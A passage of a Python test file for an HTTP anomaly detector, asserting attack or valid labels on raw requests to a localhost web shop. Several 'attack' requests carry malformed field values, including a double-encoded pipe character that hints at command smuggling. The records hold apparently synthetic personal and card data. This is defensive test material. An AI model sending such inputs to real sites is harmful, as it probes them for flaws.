Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=34CF1A48AE7BAF2693798E6B98AD7673
Content-Type: application/x-www-form-urlencoded
Connection: close
Content-Length: 252

modo=registro&login=von_ende6&password=2er9rqu5a&nombre=Helda&apellidos=Nebot+Curell&emailA=vadis%40clubdegolf.com.gf&dni=05120273J&direccion=C%2F+Guardia+Civil+181+10%3FE&ciudad=Albal%E1&cp=42107&provincia=Guadalajara&ntc=6734713412721708&B1=Registrar
""", has_body=True) == True

def test_request_id_8576_attack():
        assert is_anomalous("""POST http://localhost:8080/tienda1/publico/anadir.jsp HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=BC7ED3A18A897D8FEE6847A7DD8982A1
Content-Type: application/x-www-form-urlencoded
Connection: close
Content-Length: 72

id=2%257C&nombre=Vino+Rioja&precio=85&cantidad=18&B1=A%F1adir+al+carrito
""", has_body=True) == True

def test_request_id_9069_attack():
        assert is_anomalous("""GET http://localhost:8080/tienda1/miembros/editar.jsp?modo=registro&login=dorotich&password=eNcORnAduRa&nombre=Tr%E1nsito&apellidos=Eynard+Weffer&email=good%40permutatucasa.tv&dni=11133160X&direccion=Pl.+Flores+y+Mariposas+92+&ciudad=Palafrugell&cp=43830&provincia=Oure*%2Bn*se&ntc=8873151107958070&B1=Registrar HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=82CCB86E7FB8FE8ED02F332C56F19DF6
Connection: close

null
""", has_body=False) == True

def test_request_id_21920_attack():
        assert is_anomalous("""POST http://localhost:8080/tienda1/publico/pagar.jsp HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=17AFF54C1A695D03754988A2FC91AC5C
Content-Type: application/x-www-form-urlencoded
Connection: close
Content-Length: 41

modo=insertar&precio=7602&B1=Confirmar%2F
""", has_body=True) == True


def test_request_id_737_valid():
        assert is_anomalous("""GET http://localhost:8080/tienda1/publico/vaciar.jsp?B2=Vaciar+carrito HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=E535831273DD8A3D1C0D9932FA59F59C
Connection: close

null
""", has_body=False) == False

def test_request_id_15001_valid():
        assert is_anomalous("""GET http://localhost:8080/tienda1/miembros/imagenes/zarauz.jpg HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=D70BB75ED311AB09D765D284FADCACA2
Connection: close

null
""", has_body=False) == False

def test_request_id_16025_valid():
        assert is_anomalous("""POST http://localhost:8080/tienda1/publico/autenticar.jsp HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=B54503EC69E86B9BDFFA1A2EB7147DED
Content-Type: application/x-www-form-urlencoded
Connection: close
Content-Length: 59

modo=entrar&login=janna&pwd=eusquero&remember=off&B1=Entrar
""", has_body=True) == False

def test_request_id_10915_valid():
        assert is_anomalous("""POST http://localhost:8080/tienda1/publico/caracteristicas.jsp HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=4E661F932928404969F62694E921F43C
Content-Type: application/x-www-form-urlencoded
Connection: close
Content-Length: 4

id=1
""", has_body=True) == False

def test_request_id_7082_valid():
        assert is_anomalous("""GET http://localhost:8080/tienda1/miembros/index.jsp HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=C61FBBEEE45E049ABE4DB9B7E1B47D54
Connection: close

null
""", has_body=False) == False

def test_request_id_11591_valid():
        assert is_anomalous("""GET http://localhost:8080/tienda1/imagenes/logo.gif HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=A53D159B0F23CDF15AF7AF825C939170
Connection: close

null
""", has_body=False) == False

def test_request_id_17603_valid():
        assert is_anomalous("""GET http://localhost:8080/tienda1/imagenes/logo.gif HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=31E0CEB3DC8AF82E8FCC59C354940BE0
Connection: close

null
""", has_body=False) == False

def test_request_id_21484_valid():
        assert is_anomalous("""POST http://localhost:8080/tienda1/miembros/editar.jsp HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=C5E73285562C282B251C5DF94AA465D1
Content-Type: application/x-www-form-urlencoded
Connection: close
Content-Length: 239

modo=registro&login=dyment&password=Z5R1174oSa&nombre=Sadoc&apellidos=Oruna&email=lewwis.mall%40epbx.pg&dni=62162273N&direccion=C%2F+Veinat+De+Cerdanyola%2C+3+6E&ciudad=Tagamanent&cp=09133&provincia=Le%F3n&ntc=3798715775380607&B1=Registrar
""", has_body=True) == False

def test_request_id_25836_valid():
        assert is_anomalous("""GET http://localhost:8080/tienda1/miembros/imagenes/ogono.jpg HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=8E8215901A858487064A6D495B02EE32
Connection: close

null
""", has_body=False) == False

def test_request_id_18647_valid():
        assert is_anomalous("""GET http://localhost:8080/tienda1/imagenes/logo.gif HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=F588D237EAA22F739AF4D9D23B092BC4
Connection: close

null
""", has_body=False) == False

def test_request_id_6784_valid():
        assert is_anomalous("""POST http://localhost:8080/tienda1/publico/registro.jsp HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=EAC52720DA1FE0415EBC43C33B791820
Content-Type: application/x-www-form-urlencoded
Connection: close
Content-Length: 245

modo=registro&login=maciel&password=f36hu1a&nombre=Clever&apellidos=Zachrisson+Satalia&email=demarco_phuong%40be%F1esmer.me&dni=79506626L&direccion=Duesaigues+80%2C+&ciudad=Beniarj%F3&cp=50136&provincia=Valencia&ntc=1606552249491882&B1=Registrar
""", has_body=True) == False

def test_request_id_33111_valid():
        assert is_anomalous("""GET http://localhost:8080/tienda1/miembros/editar.jsp?modo=registro&login=chian&password=bal%F3n&nombre=Alarico&apellidos=Gelis&email=ruick_heasley4%4018horas.ro&dni=49449729M&direccion=C%2F+Pla+Des+Monestir+4%2C+2C&ciudad=Acebr%F3n%2C+El&cp=04858&provincia=Teruel&ntc=8320964749931174&B1=Registrar HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=3608D6B4B9B5493E49C2739B24F73682
Connection: close

null
""", has_body=False) == False